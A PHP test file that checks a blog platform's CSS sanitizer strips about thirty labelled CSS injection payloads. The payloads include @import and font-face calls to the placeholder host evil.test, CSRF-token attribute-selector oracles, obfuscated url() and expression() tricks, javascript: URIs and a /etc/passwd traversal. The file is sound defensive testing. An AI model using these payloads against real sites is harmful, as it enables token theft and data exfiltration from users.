<?php

use App\Modules\BlogPortal\Services\BlogPortalService;
use App\Modules\BlogPortal\Services\CssAstSanitizer;
use App\Modules\User\Models\User;
use Illuminate\Foundation\Testing\RefreshDatabase;

uses(RefreshDatabase::class);

test('blocks 30+ OWASP WSTG CSS injection, exfiltration, and UI redressing payloads', function () {
    $sanitizer = app(CssAstSanitizer::class);

    $attackPayloads = [
        'import basic' => '@import "https://evil.test/steal.css";',
        'import url' => '@import url(https://evil.test/steal.css);',
        'import escaped' => '@\\69\\6d\\70\\6f\\72\\74 "https://evil.test/a.css";',
        'import comment' => '@imp/**/ort "https://evil.test/b.css";',
        'import nested inside media' => '@media screen { @import "https://evil.test/c.css"; }',
        'font-face keylogger' => '@font-face { font-family: spy; src: url(https://evil.test/a); unicode-range: U+0041; }',
        'charset rule' => '@charset "UTF-7";',
        'namespace rule' => '@namespace svg "http://www.w3.org/2000/svg";',
        'csrf attribute prefix' => 'input[name=csrf_token][value^="a"] { background: url(/storage/ok.png); }',
        'csrf attribute starts with escaped' => 'input[value^="abc"] { color: red; }',
        'attribute contains' => 'a[href*="token"] { color: red; }',
        'attribute ends' => 'input[name$="secret"] { color: red; }',
        'attribute tilde' => '[class~="csrf"] { color: red; }',
        'attribute pipe' => '[lang|="vi"] { color: red; }',
        'any value attribute' => 'input[value="x"] { color: red; }',
        'platform shell targeting' => '.platform-shell { display: none !important; }',
        'protected island targeting' => '.platform-protected-island { opacity: 0; visibility: hidden; }',
        'nested protected island' => '#blog-canvas .platform-protected-island { display: none; }',
        'external url' => '.ycntmod { background-image: url(https://evil.test/leak.png); }',
        'escaped url keyword' => '.ycntmod { background: \\75\\72\\6c(https://evil.test/escaped.png); }',
        'comment split url keyword' => '.ycntmod { background: u/**/rl(https://evil.test/comment.png); }',
        'data uri url' => '.ycntmod { background: url(data:image/svg+xml;base64,PHN2Zz4=); }',
        'javascript uri' => '.ycntmod { background: url(javascript:alert(1)); }',
        'vbscript uri' => '.ycntmod { background: url(vbscript:msgbox(1)); }',
        'ie expression' => '.ycntmod { color: expression(alert(1)); }',
        'escaped expression' => '.ycntmod { color: ex/**/pression(alert(1)); }',
        'behavior htc' => '.ycntmod { behavior: url(/storage/xss.htc); }',
        'moz binding' => '.ycntmod { -moz-binding: url(/storage/xbl.xml); }',
        'z-index overlay' => '.ycntmod { z-index: 9999; }',
        'position fixed hijack' => '.ycntmod { position: fixed; top: 0; }',
        'path traversal storage' => '.ycntmod { background: url(/storage/../../etc/passwd); }',
        'protocol relative url' => '.ycntmod { background: url(//evil.test/leak.png); }',
        'attr exfiltration' => '.ycntmod { content: attr(data-secret); }',
    ];

    foreach ($attackPayloads as $label => $payload) {
        $result = $sanitizer->sanitize($payload, 42);
        expect($result['css'])
            ->not->toContain('evil.test', "Payload leaked external domain [{$label}]")
            ->not->toContain('@import', "Payload kept @import [{$label}]")
            ->not->toContain('@font-face', "Payload kept @font-face [{$label}]")
            ->not->toContain('platform-protected-island {', "Payload targeted protected island [{$label}]")
            ->not->toContain('platform-shell', "Payload targeted platform shell [{$label}]")
            ->not->toContain('value^=', "Payload kept attribute oracle [{$label}]")
            ->not->toContain('href*=', "Payload kept attribute oracle [{$label}]")
            ->not->toContain('expression', "Payload kept expression [{$label}]")
            ->not->toContain('javascript:', "Payload kept javascript: [{$label}]")
            ->not->toContain('-moz-binding', "Payload kept -moz-binding [{$label}]")
            ->not->toContain('behavior', "Payload kept behavior [{$label}]")
            ->not->toContain('position:', "Payload kept position [{$label}]")
            ->not->toContain('z-index: 9999', "Payload kept high z-index [{$label}]");
    }

    // Over-limit byte size & rule count caps
    $hugeCss = str_repeat(".ycntmod { color: #111; }\n", 600);
    $resHuge = $sanitizer->sanitize($hugeCss, 42);
    expect($resHuge['rule_count'])->toBeLessThanOrEqual(300);
    expect($resHuge['warnings'])->not->toBeEmpty();

    $tooLarge = str_repeat(".ycntmod { color: #123456; }\n", 1500);
    $resBytes = $sanitizer->sanitize($tooLarge, 42);
    expect($resBytes['warnings'])->not->toBeEmpty();
});

test('preserves valid Yahoo 360 Plus hooks with AST prefixing and @scope donut isolation', function () {
    $sanitizer = app(CssAstSanitizer::class);

    $validCss = <<<'CSS'
    BODY.blog_my { background-color: #111827; background-image: url(/storage/y360/bg.webp); }
    BODY.guestbook .ycntmod { opacity: 0.9; }
    #yblogtitle .mbd { color: #fde68a; letter-spacing: 1px; }
    [data-module-type="blast"] { border-radius: 8px; }
    @keyframes floaty { from { opacity: 0.7; } to { opacity: 1; } }
    .ycntmod { animation: floaty 2s ease infinite; z-index: 25; }
    @media (max-width: 768px) { .ycntmod { padding: 8px; } }
    CSS;

    $out = $sanitizer->sanitize($validCss, 77);
    expect($out['warnings'])->toBe([]);
    expect($out['css'])
        ->toStartWith('@scope (.y360-main) to (.platform-protected-island)')
        ->toContain('#blog-canvas[data-blog-id="77"][data-page-context="home"]')
        ->toContain('#blog-canvas[data-blog-id="77"][data-page-context="guestbook"] .ycntmod')
        ->toContain('#blog-canvas[data-blog-id="77"] #yblogtitle .mbd')
        ->toContain('#blog-canvas[data-blog-id="77"] [data-module-type="blast"]')
        ->toContain('@keyframes y360b77_floaty')
        ->toContain('animation: y360b77_floaty 2s ease infinite;')
        ->toContain('url("/storage/y360/bg.webp")')
        ->toContain('@media (max-width: 768px)');
});

test('theme.css endpoint serves immutable cached stylesheet with design tokens and sanitized custom CSS', function () {
    $user = User::factory()->create(['username' => 'css_owner']);
    $portal = app(BlogPortalService::class);
    $blog = $portal->ensureBlogForUser($user);

    $this->actingAs($user);
    $this->put('/cai-dat-blog/theme', [
        'base_preset_id' => 'plus-purple',
        'blog_bg_color' => '#221133',
        'blog_cursor' => 'sparkle',
        'raw_custom_css' => ".ycntmod { border-radius: 14px; }\n@import \"https://evil.test/x.css\";",
    ])->assertRedirect('/cai-dat-blog');

    $cssUrl = $portal->themeCssUrl($blog->fresh());

    $res = $this->get($cssUrl)->assertOk();
    expect($res->headers->get('Content-Type'))->toContain('text/css');
    expect($res->headers->get('Cache-Control'))->toContain('immutable');
    expect($res->headers->get('ETag'))->not->toBeNull();
    expect($res->getContent())
        ->toContain('--blog-bg-color: #221133;')
        ->toContain('@scope (.y360-main) to (.platform-protected-island)')
        ->toContain('#blog-canvas[data-blog-id="'.$blog->getKey().'"] .ycntmod')
        ->toContain('border-radius: 14px;')
        ->not->toContain('evil.test');
});
